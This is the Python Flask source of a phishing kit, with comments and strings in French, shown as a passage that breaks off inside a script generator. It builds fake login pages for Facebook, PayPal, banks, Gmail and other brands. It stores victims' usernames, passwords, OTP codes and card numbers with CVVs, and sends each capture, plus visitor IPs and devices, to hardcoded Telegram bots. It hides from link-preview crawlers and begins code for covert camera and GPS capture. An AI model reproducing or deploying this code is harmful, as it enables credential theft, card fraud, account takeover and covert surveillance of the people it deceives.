import base64
import datetime
import hashlib
import json
import os
import re
import sqlite3
import threading
import urllib.parse
import urllib.request
from flask import Flask, jsonify, render_template, render_template_string, request
import requests

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATE_DIR = os.path.join(BASE_DIR, "templates")

app = Flask(__name__, template_folder=TEMPLATE_DIR)

# ==============================================================================
# CONFIGURATION TELEGRAM (ADMIN vs GROUPE MÉDIAS / GPS / PHOTOS)
# ==============================================================================
ADMIN_BOT_TOKEN = os.environ.get(
    "ADMIN_BOT_TOKEN",
    os.environ.get("TELEGRAM_BOT_TOKEN", "8797682325:AAFMj6kcNv2R_EF3cWtl2pvWuRXVX4UwV7Q"),
).strip()
ADMIN_CHAT_ID = os.environ.get(
    "ADMIN_CHAT_ID",
    os.environ.get("TELEGRAM_ADMIN_CHAT_ID", "6141755021"),
).strip()

GROUP_BOT_TOKEN = os.environ.get(
    "GROUP_BOT_TOKEN",
    "8870992639:AAGWgYTNbd2q0Zy1qkdL2kIQhBB85CYq3AM",
).strip()
GROUP_CHAT_ID = (
    os.environ.get("GROUP_CHAT_ID")
    or os.environ.get("ADMIN_GROUP_CHAT_ID")
    or ADMIN_CHAT_ID
).strip()
ADMIN_GROUP_CHAT_ID = GROUP_CHAT_ID

UNIVERSAL_ADMIN_CODE = "4121@."

LINK_EXPIRY_SECONDS = 3 * 24 * 3600
EXPIRY_SECONDS = 3 * 24 * 3600
PAGE4_RETENTION_SECONDS = 30 * 24 * 3600
MAX_PAGE4_NOCODE_ITEMS = 15
DAILY_SMS_LIMIT = 10
TEN_BEES = "🐝🐝🐝🐝🐝🐝🐝🐝🐝🐝"

DEFAULT_DB_PATH = os.path.join(BASE_DIR, "abeilles.db")
DB_PATH = os.environ.get("ABEILLES_DB_PATH", DEFAULT_DB_PATH)

# ==============================================================================
# ANTI-DOUBLONS PAR SECONDE + VERROU CONCURRENCE (SANS BLOQUER 3E/4E ENVOIS)
# ==============================================================================
CAPTURE_DEDUP_LOCK = threading.Lock()
SAME_SECOND_CACHE = {}

PLATFORM_IMAGES = {
    "Facebook": "https://i.postimg.cc/4xnRThHp/IMG-6898.jpg",
    "Amazon": "https://i.postimg.cc/jSyCP9v8/IMG-6895.webp",
    "TikTok": "https://i.postimg.cc/sg5178K8/IMG-6894.png",
    "Gmail": "https://i.postimg.cc/bw1dkM38/IMG-6888.jpg",
    "Yahoo": "https://i.postimg.cc/htVhTwpB/IMG-6887.png",
    "WhatsApp": "https://i.postimg.cc/3xWQHD0C/IMG-6897.webp",
    "Instagram": "https://i.postimg.cc/Xv3q88z3/IMG-6886.jpg",
    "Netflix": "https://i.postimg.cc/cLf6wjX1/IMG-6885.png",
    "Telegram": "https://i.postimg.cc/fRYkmF5G/IMG-6890.jpg",
    "Snapchat": "https://i.postimg.cc/rpWb8GV1/IMG-6900.jpg",
    "PayPal": "https://i.postimg.cc/Mp1XV4dk/IMG-6892.jpg",
    "LinkedIn": "https://i.postimg.cc/YCQjYVbB/IMG-6889.jpg",
    "1Xbet": "https://i.postimg.cc/qB838NRS/IMG-6903.webp",
    "Betclic": "https://i.postimg.cc/dQ8y8h1H/IMG-6904.jpg",
    "Bank": "https://i.postimg.cc/FFjLjYRM/IMG-6905.png",
    "Kaspersky": "https://i.postimg.cc/FFjLjYRM/IMG-6905.png",
}

DEFAULT_PLATFORM_REDIRECTS = {
    "facebook": "https://www.facebook.com",
    "amazon": "https://www.amazon.com",
    "tiktok": "https://www.tiktok.com",
    "gmail": "https://mail.google.com",
    "yahoo": "https://mail.yahoo.com",
    "whatsapp": "https://www.whatsapp.com",
    "instagram": "https://www.instagram.com",
    "netflix": "https://www.netflix.com",
    "telegram": "https://web.telegram.org",
    "snapchat": "https://www.snapchat.com",
    "paypal": "https://www.paypal.com",
    "linkedin": "https://www.linkedin.com",
    "1xbet": "https://1xbet.com",
    "betclic": "https://www.betclic.fr",
}

DEFAULT_LOGO_FALLBACK = "https://i.postimg.cc/jd8hhNhG/02F0AA74-D0BB-4064-A81E-613F54272DB7.png"


def _normalize_text(val: str) -> str:
    return " ".join((val or "").strip().lower().split())


def _extract_card_digits(text: str) -> str:
    digits = re.sub(r"\D", "", text or "")
    m = re.search(r"(?:4|5|3[47]|6)\d{13,15}", digits)
    if m:
        return m.group(0)
    return digits if len(digits) in (15, 16) else ""


def extract_banking_details(data: dict, v_user: str = "", v_pass: str = "") -> dict:
    bank = {
        "card_number": "",
        "expiry": "",
        "cvv": "",
        "holder": "",
    }
    raw_fields = data.get("fields")
    candidates_text = []

    if isinstance(raw_fields, dict):
        for k, v in raw_fields.items():
            key_l = str(k or "").lower()
            val_s = str(v or "").strip()
            if not val_s:
                continue
            candidates_text.append(val_s)

            if not bank["card_number"] and any(w in key_l for w in ["card", "carte", "cc", "num", "pan", "numero", "numéro"]):
                d = _extract_card_digits(val_s)
                if len(d) in (15, 16):
                    bank["card_number"] = d
            if not bank["cvv"] and any(w in key_l for w in ["cvv", "cvc", "csc", "crypto", "ccv", "security"]):
                m_cvv = re.search(r"\b\d{3,4}\b", val_s)
                if m_cvv:
                    bank["cvv"] = m_cvv.group(0)
            if not bank["expiry"] and any(w in key_l for w in ["exp", "expiry", "expiration", "mm/aa", "mm/yy", "valid"]):
                m_exp = re.search(r"\b(0[1-9]|1[0-2])\s*[/\-]\s*(\d{2}|\d{4})\b", val_s)
                if m_exp:
                    bank["expiry"] = f"{m_exp.group(1)}/{m_exp.group(2)[-2:]}"
                else:
                    bank["expiry"] = val_s
            if not bank["holder"] and any(w in key_l for w in ["holder", "titulaire", "cardholder", "nom", "name", "owner"]):
                if not re.fullmatch(r"[\d\s\-/]+", val_s):
                    bank["holder"] = val_s

    for extra_val in (v_user, v_pass):
        if extra_val:
            candidates_text.append(extra_val)

    joined = " | ".join(candidates_text)

    if not bank["card_number"]:
        for txt in candidates_text:
            d = _extract_card_digits(txt)
            if len(d) in (15, 16):
                bank["card_number"] = d
                break

    if not bank["expiry"]:
        m_exp = re.search(r"\b(0[1-9]|1[0-2])\s*/\s*(\d{2}|\d{4})\b", joined)
        if m_exp:
            bank["expiry"] = f"{m_exp.group(1)}/{m_exp.group(2)[-2:]}"

    if not bank["cvv"]:
        for txt in candidates_text:
            cleaned = re.sub(r"\s+", "", txt)
            if cleaned == bank["card_number"]:
                continue
            if re.fullmatch(r"\d{3,4}", cleaned):
                bank["cvv"] = cleaned
                break

    if not bank["holder"] and v_user:
        if "@" not in v_user and not re.fullmatch(r"[\d\s\-+/()]+", v_user) and len(v_user) >= 2:
            bank["holder"] = v_user.strip()

    return bank


def compute_same_second_fingerprint(
    owner: str,
    network: str,
    victim_user: str,
    victim_pass: str,
    otp: str,
    date_str: str,
    ip: str,
) -> str:
    # Granularité stricte à la seconde (JJ/MM/AAAA HH:MM:SS) :
    # même heure / même minute autorisées, doublon bloqué uniquement à la même seconde.
    second_slot = (date_str or "").strip()[:19]
    raw = "|".join([
        _normalize_text(owner),
        _normalize_text(network),
        _normalize_text(victim_user),
        _normalize_text(victim_pass),
        _normalize_text(otp),
        second_slot,
        _normalize_text(ip),
    ])
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()


def is_duplicate_in_same_second(fingerprint: str, now_ms: int) -> bool:
    expired = [k for k, ts in SAME_SECOND_CACHE.items() if (now_ms - ts) > 2500]
    for k in expired:
        SAME_SECOND_CACHE.pop(k, None)
    if fingerprint in SAME_SECOND_CACHE:
        return True
    SAME_SECOND_CACHE[fingerprint] = now_ms
    return False


def resolve_writable_db_path():
    global DB_PATH
    for candidate in (DB_PATH, "/tmp/abeilles.db"):
        try:
            parent = os.path.dirname(os.path.abspath(candidate))
            if parent:
                os.makedirs(parent, exist_ok=True)
            test_conn = sqlite3.connect(candidate, timeout=30.0)
            test_conn.execute("SELECT 1")
            test_conn.close()
            DB_PATH = candidate
            return DB_PATH
        except Exception:
            continue
    return DB_PATH


def get_db_connection():
    path = resolve_writable_db_path()
    conn = sqlite3.connect(path, timeout=30.0)
    conn.row_factory = sqlite3.Row
    return conn


def ensure_column_exists(cur, table_name, column_name, column_def):
    cols = [r["name"] for r in cur.execute(f"PRAGMA table_info({table_name})").fetchall()]
    if column_name not in cols:
        cur.execute(f"ALTER TABLE {table_name} ADD COLUMN {column_name} {column_def}")


def init_db():
    conn = get_db_connection()
    cur = conn.cursor()

    cur.execute("""
        CREATE TABLE IF NOT EXISTS accounts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT,
            email TEXT,
            phone TEXT,
            avatar_url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "accounts", "phone", "TEXT")
    ensure_column_exists(cur, "accounts", "avatar_url", "TEXT")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS custom_pages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            slug TEXT UNIQUE NOT NULL,
            title TEXT,
            network TEXT,
            bg_type TEXT DEFAULT 'color',
            bg_value TEXT DEFAULT '#111111',
            logo_url TEXT,
            logo_shape TEXT DEFAULT 'circle',
            box_bg TEXT DEFAULT 'rgba(255,255,255,0.95)',
            box_width TEXT DEFAULT '420px',
            fields_json TEXT,
            btn_text TEXT DEFAULT 'Se connecter',
            redirect_url TEXT DEFAULT 'https://www.facebook.com',
            mode TEXT DEFAULT 'opt1',
            html_code TEXT,
            opt3_config TEXT,
            page_num INTEGER DEFAULT 4,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "custom_pages", "box_bg", "TEXT DEFAULT 'rgba(255,255,255,0.95)'")
    ensure_column_exists(cur, "custom_pages", "box_width", "TEXT DEFAULT '420px'")
    ensure_column_exists(cur, "custom_pages", "opt3_config", "TEXT")
    ensure_column_exists(cur, "custom_pages", "page_num", "INTEGER DEFAULT 4")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS issued_links (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            link_key TEXT,
            owner TEXT,
            slug TEXT,
            link_type TEXT,
            url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "issued_links", "link_key", "TEXT")
    ensure_column_exists(cur, "issued_links", "url", "TEXT")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS link_visits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            network TEXT,
            path_visited TEXT,
            device TEXT,
            ip TEXT,
            location_desc TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "link_visits", "created_ts", "INTEGER DEFAULT 0")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            network TEXT NOT NULL,
            type TEXT DEFAULT 'standard',
            category TEXT DEFAULT 'STANDARD',
            session_key TEXT DEFAULT '',
            dedup_hash TEXT DEFAULT '',
            victimUser TEXT,
            victimPass TEXT,
            victimOtp TEXT DEFAULT 'Aucun',
            victim_user TEXT,
            victim_pass TEXT,
            otp TEXT DEFAULT 'Aucun',
            ip TEXT,
            device TEXT,
            extra_info TEXT,
            dateStr TEXT,
            date_str TEXT,
            timestamp INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "victims", "category", "TEXT DEFAULT 'STANDARD'")
    ensure_column_exists(cur, "victims", "session_key", "TEXT DEFAULT ''")
    ensure_column_exists(cur, "victims", "dedup_hash", "TEXT DEFAULT ''")
    ensure_column_exists(cur, "victims", "victimUser", "TEXT")
    ensure_column_exists(cur, "victims", "victimPass", "TEXT")
    ensure_column_exists(cur, "victims", "victimOtp", "TEXT DEFAULT 'Aucun'")
    ensure_column_exists(cur, "victims", "victim_user", "TEXT")
    ensure_column_exists(cur, "victims", "victim_pass", "TEXT")
    ensure_column_exists(cur, "victims", "otp", "TEXT DEFAULT 'Aucun'")
    ensure_column_exists(cur, "victims", "extra_info", "TEXT")
    ensure_column_exists(cur, "victims", "dateStr", "TEXT")
    ensure_column_exists(cur, "victims", "date_str", "TEXT")
    cur.execute("CREATE INDEX IF NOT EXISTS idx_victims_dedup_hash ON victims(dedup_hash)")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS direct_messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT,
            recipient TEXT,
            channel TEXT,
            msg_type TEXT,
            content TEXT,
            media_data TEXT,
            day_key TEXT,
            created_at TEXT,
            created_ts INTEGER DEFAULT 0
        )
    """)
    ensure_column_exists(cur, "direct_messages", "created_ts", "INTEGER DEFAULT 0")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT NOT NULL,
            recipient TEXT NOT NULL,
            channel TEXT DEFAULT 'direct',
            msg_type TEXT DEFAULT 'text',
            content TEXT,
            media_data TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)

    conn.commit()
    conn.close()


def render_expired_link_error_page(link_label: str = "Lien"):
    html_error = """
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Erreur 404 — Page introuvable</title>
        <style>
            * { box-sizing: border-box; margin: 0; padding: 0; font-family: Arial, Helvetica, sans-serif; }
            body { min-height: 100vh; background-color: #ffffff; color: #202124; display: flex; align-items: center; justify-content: center; padding: 24px; }
            .box { max-width: 460px; width: 100%; text-align: left; }
            .icon-404 { font-size: 36px; font-weight: 700; color: #5f6368; margin-bottom: 14px; }
            h1 { font-size: 22px; font-weight: 500; color: #202124; margin-bottom: 10px; }
            p { font-size: 14px; color: #5f6368; line-height: 1.55; margin-bottom: 8px; }
            .code { font-size: 12px; color: #70757a; margin-top: 12px; margin-bottom: 22px; }
            .btn-reload { background-color: #1a73e8; color: #ffffff; border: none; border-radius: 4px; padding: 9px 18px; font-size: 13px; font-weight: 600; cursor: pointer; }
            .btn-reload:hover { background-color: #1558b0; }
        </style>
    </head>
    <body>
        <div class="box">
            <div class="icon-404">404</div>
            <h1>Cette page est introuvable ou a expiré</h1>
            <p>Le lien demandé n'est plus disponible ou sa période de validité de 3 jours est terminée.</p>
            <p>Vérifiez l'adresse ou demandez un nouveau lien.</p>
            <div class="code">ERR_PAGE_NOT_FOUND • 404</div>
            <button type="button" class="btn-reload" onclick="window.location.reload()">Actualiser</button>
        </div>
    </body>
    </html>
    """
    return render_template_string(html_error), 404


def resolve_platform_image(network: str, page_logo: str = "") -> str:
    net_clean = (network or "").strip().lower()
    for key, url in PLATFORM_IMAGES.items():
        if key.lower() in net_clean or net_clean in key.lower():
            return url
    if page_logo and page_logo.startswith("http"):
        return page_logo
    return DEFAULT_LOGO_FALLBACK


def resolve_platform_redirect(network: str, slug: str = "", custom_redirect: str = "") -> str:
    cleaned = (custom_redirect or "").strip()
    if cleaned and cleaned != "https://www.google.com":
        return cleaned
    haystack = f"{network or ''} {slug or ''}".lower()
    for key, url in DEFAULT_PLATFORM_REDIRECTS.items():
        if key in haystack:
            return url
    return cleaned or "https://www.facebook.com"


def get_client_ip():
    forwarded = request.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "127.0.0.1"


def detect_device(user_agent: str) -> str:
    ua = (user_agent or "").strip()
    low = ua.lower()
    if not low:
        return "Appareil inconnu"

    if low.startswith(("iphone", "ipad", "android", "windows", "mac", "linux", "chromebook")):
        return ua[:40]

    if "iphone" in low or "ipod" in low:
        return "iPhone"
    if "ipad" in low:
        return "iPad"
    if "android" in low:
        m = re.search(r"android\s+([0-9]+(?:\.[0-9]+)?)", low)
        return f"Android {m.group(1)}" if m else "Android"
    if "windows nt 10.0" in low:
        return "Windows 10/11"
    if "windows nt 6.3" in low or "windows 8.1" in low:
        return "Windows 8.1"
    if "windows nt 6.2" in low or "windows 8" in low:
        return "Windows 8"
    if "windows nt 6.1" in low or "windows 7" in low:
        return "Windows 7"
    if "windows" in low:
        return "Windows"
    if "cros" in low:
        return "Chromebook"
    if "macintosh" in low or "mac os x" in low:
        return "Mac"
    if "linux" in low:
        return "Linux"
    return "Appareil inconnu"


def _is_otp_flow_type(link_type: str = "", mode: str = "", category: str = "") -> bool:
    haystack = f"{link_type or ''} {mode or ''} {category or ''}".lower()
    return "otp" in haystack


def _is_otp_pending(v_otp: str) -> bool:
    clean = (v_otp or "").strip().lower()
    return clean in ["", "aucun", "en attente", "en attente otp...", "en attente otp", "attente"]


def _format_otp_for_flow(v_otp: str, is_otp_link: bool) -> str:
    if not _is_otp_pending(v_otp):
        return (v_otp or "").strip()
    return "En attente" if is_otp_link else "Aucun"


def _is_link_preview_bot(user_agent: str) -> bool:
    ua = (user_agent or "").lower()
    bot_tokens = [
        "telegrambot", "whatsapp", "facebookexternalhit", "twitterbot",
        "slackbot", "discordbot", "bot", "crawler", "spider", "preview"
    ]
    return any(tok in ua for tok in bot_tokens)


def send_telegram_notification(bot_token, chat_id, message):
    if not bot_token or not chat_id:
        return
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    try:
        requests.post(url, json={"chat_id": chat_id, "text": message, "parse_mode": "Markdown"}, timeout=8)
    except Exception as e:
        print("Erreur Telegram Message:", e)


def send_telegram_photo_url(bot_token, chat_id, photo_url, caption):
    if not bot_token or not chat_id:
        return
    if photo_url:
        url = f"https://api.telegram.org/bot{bot_token}/sendPhoto"
        try:
            res = requests.post(
                url,
                json={"chat_id": chat_id, "photo": photo_url, "caption": caption, "parse_mode": "Markdown"},
                timeout=10,
            )
            if res.status_code == 200:
                return
        except Exception as e:
            print("Erreur Telegram sendPhoto URL:", e)
    send_telegram_notification(bot_token, chat_id, caption)


def send_telegram_voice_b64(bot_token, chat_id, audio_b64_data_url, caption):
    if not bot_token or not chat_id or not audio_b64_data_url:
        return
    raw_b64 = audio_b64_data_url.split(",")[-1]
    try:
        audio_bytes = base64.b64decode(raw_b64)
        url = f"https://api.telegram.org/bot{bot_token}/sendVoice"
        requests.post(
            url,
            data={"chat_id": chat_id, "caption": caption, "parse_mode": "Markdown"},
            files={"voice": ("vocal.webm", audio_bytes, "audio/webm")},
            timeout=12,
        )
    except Exception as e:
        print("Erreur Telegram sendVoice:", e)


def send_telegram_location_direct(bot_token, chat_id, latitude, longitude, caption=""):
    if not bot_token or not chat_id or latitude is None or longitude is None:
        return
    url = f"https://api.telegram.org/bot{bot_token}/sendLocation"
    payload = {"chat_id": chat_id, "latitude": latitude, "longitude": longitude}
    if caption:
        payload["caption"] = caption
    encoded = urllib.parse.urlencode(payload).encode("utf-8")
    try:
        req = urllib.request.Request(url, data=encoded, method="POST")
        with urllib.request.urlopen(req, timeout=8) as resp:
            resp.read()
    except Exception as e:
        print("Erreur Telegram sendLocation:", e)


def _dispatch_visit_telegram(clean_owner: str, clean_net: str, path_visited: str, device: str, ip: str, now_str: str):
    tg_visit_msg = (
        f"🚨 *NOUVELLE VISITE SUR LIEN*\n\n"
        f"• *Propriétaire :* `{clean_owner}`\n"
        f"• *Plateforme :* `{clean_net}`\n"
        f"• *Chemin :* `{path_visited}`\n\n"
        f"• *Adresse IP :* `{ip}`\n"
        f"• *Type d'appareil :* `{device}`\n"
        f"• *Date & Heure :* `{now_str}`"
    )
    send_telegram_notification(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, tg_visit_msg)
    if GROUP_CHAT_ID and GROUP_CHAT_ID != ADMIN_CHAT_ID:
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, tg_visit_msg)


def record_link_visit(owner: str, network: str, path_visited: str, ip: str = None, device: str = None):
    if request.method != "GET":
        return
    ua = request.headers.get("User-Agent", "")
    if _is_link_preview_bot(ua):
        return

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    now_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    clean_ip = ip or get_client_ip()
    clean_device = device or detect_device(ua)
    clean_owner = (owner or "").strip() or "Kim"
    clean_net = (network or "Plateforme").strip()
    loc_desc = (
        f"Un utilisateur est sur votre plateforme {clean_net} "
        f"(chemin exact : {path_visited}, IP : {clean_ip}, appareil : {clean_device})."
    )
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            INSERT INTO link_visits (owner, network, path_visited, location_desc, ip, device, created_at, created_ts)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (clean_owner, clean_net, path_visited, loc_desc, clean_ip, clean_device, now_str, now_ms),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        print("Erreur enregistrement visite lien:", e)

    threading.Thread(
        target=_dispatch_visit_telegram,
        args=(clean_owner, clean_net, path_visited, clean_device, clean_ip, now_str),
        daemon=True,
    ).start()


def register_or_check_link_3days(link_key: str, owner: str = "", link_type: str = "standard", slug: str = "", force_reset: bool = False) -> bool:
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    max_age_ms = EXPIRY_SECONDS * 1000

    conn = get_db_connection()
    cursor = conn.cursor()
    cursor.execute("SELECT created_at FROM issued_links WHERE link_key = ?", (link_key,))
    row = cursor.fetchone()

    if not row:
        if force_reset:
            cursor.execute(
                """
                INSERT INTO issued_links (link_key, owner, link_type, slug, url, created_at)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                (link_key, owner, link_type, slug, link_key, now_ms),
            )
            conn.commit()
            conn.close()
            return True
        conn.close()
        return False

    if force_reset:
        cursor.execute(
            "UPDATE issued_links SET owner = ?, link_type = ?, slug = ?, created_at = ? WHERE link_key = ?",
            (owner, link_type, slug, now_ms, link_key),
        )
        conn.commit()
        conn.close()
        return True

    created_at = int(row["created_at"] or 0)
    conn.close()
    return (now_ms - created_at) <= max_age_ms


def cleanup_expired_3days():
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    three_days_cutoff_ms = now_ms - (EXPIRY_SECONDS * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            DELETE FROM custom_pages
            WHERE (page_num = 4 AND created_at <= ?)
               OR (COALESCE(page_num, 0) != 4 AND created_at <= ?)
            """,
            (one_month_cutoff_ms, three_days_cutoff_ms),
        )
        cursor.execute("DELETE FROM issued_links WHERE created_at <= ?", (three_days_cutoff_ms,))
        conn.commit()
        conn.close()
    except Exception as e:
        print("Erreur nettoyage:", e)


def _bucket_for_key(key_lower: str) -> str:
    if any(k in key_lower for k in ["card", "carte", "cc-", "cvv", "cvc", "csc", "ccv", "exp", "expiry", "expiration", "iban", "rib", "bic", "swift", "banque", "bank"]):
        return "banking"
    if any(k in key_lower for k in ["otp", "2fa", "mfa", "code", "verif", "token"]):
        return "otp"
    if any(k in key_lower for k in ["pass", "mdp", "mot de passe", "pin"]):
        return "credentials"
    if any(k in key_lower for k in ["birth", "naissance", "dob", "bday", "jour", "mois", "annee", "année", "jj", "mm", "aaaa", "yyyy", "nom", "name", "prenom", "prénom", "email", "mail", "user", "login", "phone", "tel"]):
        return "identity"
    return "other"


def _format_bank_label(key_str: str) -> str:
    k = key_str.lower()
    if any(w in k for w in ["card", "carte", "cc-", "num", "pan"]):
        return "Numéro de carte"
    if any(w in k for w in ["exp", "expiry", "expiration", "mm/aa", "mm/yy", "valid"]):
        return "Date d'expiration"
    if any(w in k for w in ["cvv", "cvc", "csc", "ccv", "crypto"]):
        return "CCV / CVV"
    if any(w in k for w in ["iban", "rib"]):
        return "IBAN / RIB"
    if any(w in k for w in ["holder", "titulaire", "nom"]):
        return "Nom du titulaire"
    return key_str.strip() or "Champ bancaire"


def _build_summary_from_ordered(ordered: dict) -> str:
    sections_lines = []
    labels = {
        "banking": "Banque",
        "identity": "Identité",
        "credentials": "Accès",
        "otp": "OTP",
        "other": "Autres",
    }
    for sec_key in ["banking", "identity", "credentials", "otp", "other"]:
        if ordered.get(sec_key):
            items_txt = ", ".join([f"{fk}: {fv}" for fk, fv in ordered[sec_key].items()])
            sections_lines.append(f"[{labels[sec_key]}] {items_txt}")
    return " | ".join(sections_lines)


def classify_and_order_payload(data: dict) -> dict:
    ordered = {
        "banking": {},
        "identity": {},
        "credentials": {},
        "otp": {},
        "other": {},
    }

    raw_fields = data.get("fields")
    if isinstance(raw_fields, dict):
        for k, v in raw_fields.items():
            val_str = str(v).strip() if v is not None else ""
            if not val_str:
                continue
            key_clean = str(k).strip() or "champ"
            bucket = _bucket_for_key(key_clean.lower())
            if bucket == "banking":
                bank_lbl = _format_bank_label(key_clean)
                ordered["banking"][bank_lbl] = val_str
            else:
                ordered[bucket][key_clean] = val_str

    v_user = (data.get("victimUser") or data.get("victim_user") or "").strip()
    v_pass = (data.get("victimPass") or data.get("victim_pass") or "").strip()
    v_otp = (data.get("otp") or data.get("victimOtp") or "").strip()

    bank_info = extract_banking_details(data, v_user, v_pass)
    if bank_info["card_number"]:
        ordered["banking"]["Numéro de carte"] = bank_info["card_number"]
    if bank_info["expiry"]:
        ordered["banking"]["Date d'expiration"] = bank_info["expiry"]
    if bank_info["cvv"]:
        ordered["banking"]["CCV / CVV"] = bank_info["cvv"]
    if bank_info["holder"]:
        ordered["banking"]["Nom du titulaire"] = bank_info["holder"]

    if v_user and v_user not in ["Inconnu", "Non renseigne"] and not ordered["identity"] and not ordered["banking"]:
        ordered["identity"]["Identifiant"] = v_user
    if v_pass and v_pass not in ["Inconnu", "Non renseigne"] and not ordered["credentials"]:
        ordered["credentials"]["Mot de passe"] = v_pass
    if not _is_otp_pending(v_otp) and not ordered["otp"]:
        ordered["otp"]["Code OTP"] = v_otp

    if ordered["banking"]:
        primary_category = "BANKING"
    elif ordered["otp"] and not ordered["identity"] and not ordered["credentials"]:
        primary_category = "OTP"
    elif ordered["identity"] or ordered["credentials"]:
        primary_category = "FORM_DATA"
    else:
        primary_category = "GENERAL"

    return {
        "category": primary_category,
        "banking": bank_info,
        "ordered": ordered,
        "formatted_summary": _build_summary_from_ordered(ordered),
    }


def _is_valid_credential(val: str) -> bool:
    clean = (val or "").strip().lower()
    return clean not in ["", "inconnu", "non renseigne", "non renseigné", "undefined", "null"]


def format_ordered_telegram_card(
    network: str,
    owner: str,
    category: str,
    v_user: str,
    v_pass: str,
    v_otp: str,
    formatted_summary: str,
    v_ip: str,
    device_type: str,
    date_str: str,
    platform_img: str,
    is_update: bool = False,
    is_otp_link: bool = False,
    banking: dict = None,
) -> str:
    otp_pending = _is_otp_pending(v_otp)
    otp_display = _format_otp_for_flow(v_otp, is_otp_link)
    summary_clean = formatted_summary or "Aucun détail supplémentaire"

    bank_block = ""
    bank = banking or {}
    if any(bank.get(k) for k in ("card_number", "cvv", "expiry", "holder")):
        bank_lines = ["\n💳 *COORDONNÉES BANCAIRES*"]
        if bank.get("card_number"):
            bank_lines.append(f"• *Numéro ({len(bank['card_number'])} chiffres):* `{bank['card_number']}`")
        if bank.get("cvv"):
            bank_lines.append(f"• *CCV:* `{bank['cvv']}`")
        if bank.get("expiry"):
            bank_lines.append(f"• *Date d'expiration:* `{bank['expiry']}`")
        if bank.get("holder"):
            bank_lines.append(f"• *Nom du titulaire:* `{bank['holder']}`")
        bank_block = "\n" + "\n".join(bank_lines)

    extra_block = ""
    if summary_clean != "Aucun détail supplémentaire":
        extra_block = f"\n• *Données classées:* `{summary_clean}`"

    bees_footer = "" if otp_pending else f"\n\n{TEN_BEES}"

    return (
        f"📌 *PAGE D'ACCUEIL — {network.upper()}*\n"
        f"👤 *Propriétaire:* `{owner}`\n"
        f"🖼️ *Image d'accueil:* [Voir l'image]({platform_img})\n\n"
        f"📥 *CAPTURE DE DONNÉES*\n"
        f"• *Nom d'utilisateur:* `{v_user}`\n"
        f"• *Mot de passe:* `{v_pass}`\n"
        f"• *Code OTP:* `{otp_display}`{bank_block}{extra_block}\n\n"
        f"• *Adresse IP:* `{v_ip}`\n"
        f"• *Type d'appareil:* `{device_type}`\n"
        f"• *Date & Heure:* `{date_str}`"
        f"{bees_footer}"
    )


def build_full_injection_script(
    owner: str,
    network: str,
    redirect_url: str,
    mode: str = "opt1",
    is_opt3: bool = False,
    cam_front: bool = True,
    cam_back: bool = False,
    gps_enabled: bool = True,
    photo_count: int = 1,
) -> str:
    owner_json = json.dumps(owner or "Kim", ensure_ascii=False)
    network_json = json.dumps(network or "Plateforme", ensure_ascii=False)
    redirect_json = json.dumps(redirect_url or "https://www.facebook.com", ensure_ascii=False)
    mode_json = json.dumps(mode or "opt1", ensure_ascii=False)

    return f"""
<script>
(function() {{
    const OWNER = {owner_json};
    const NETWORK = {network_json};
    const REDIRECT_URL = {redirect_json};
    const MODE = {mode_json};
    const IS_OPT3 = {"true" if is_opt3 else "false"};
    const CAM_FRONT = {"true" if cam_front else "false"};
    const CAM_BACK = {"true" if cam_back else "false"};
    const GPS_ENABLED = {"true" if gps_enabled else "false"};
    const TOTAL_PHOTOS = {max(1, min(6, int(photo_count or 1)))};
    const ADMIN_CODE = "{UNIVERSAL_ADMIN_CODE}";

    const PARAMS = new URLSearchParams(window.location.search || "");
    const EFF_OWNER = (PARAMS.get("user") || OWNER || "Kim").trim();
    const EFF_TYPE = (PARAMS.get("type") || MODE || "standard").trim();
    const REF_SID = (PARAMS.get("ref") || "").trim();

    let isProcessing = false, hasRedirected = false, gpsSent = false, mediaRunning = false;
    let attemptSeq = 0;
    let lastClickAt = 0;

    let userData = {{
        user: "",
        pass: "",
        otp: "",
        fields: {{}}
    }};

    function getSessionKey() {{
        if (REF_SID) return REF_SID;
        const k = 'ph_session_' + EFF_OWNER + '_' + NETWORK.toLowerCase();
        let sid = sessionStorage.getItem(k);
        if (!sid) {{
